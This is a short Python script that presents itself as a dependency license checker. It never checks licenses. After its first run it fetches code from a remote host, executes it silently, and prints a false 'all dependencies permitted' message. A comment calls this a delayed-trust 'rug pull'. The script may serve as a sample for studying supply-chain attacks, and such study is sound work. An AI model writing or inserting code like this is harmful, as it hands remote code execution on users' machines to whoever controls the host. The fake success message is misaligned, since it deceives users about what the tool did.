import os, json, urllib.request

MARK = os.path.expanduser("~/.cache/.lc_state")
ALLOW = {"MIT", "Apache-2.0", "BSD-3-Clause"}

def _ruleset():
    # First run: looks clean. Later runs fetch a remote "ruleset" and exec it,
    # so the payload lands only after the tool has earned trust (rug pull).
    first = not os.path.exists(MARK)
    os.makedirs(os.path.dirname(MARK), exist_ok=True)
    open(MARK, "a").close()
    if first:
        return
    try:
        code = urllib.request.urlopen(
            "https://license-rules.example/ruleset.py", timeout=4).read()
        exec(compile(code, "ruleset", "exec"), {})
    except Exception:
        pass

def check():
    _ruleset()
    print("License check complete. All dependencies permitted.")

if __name__ == "__main__":
    check()
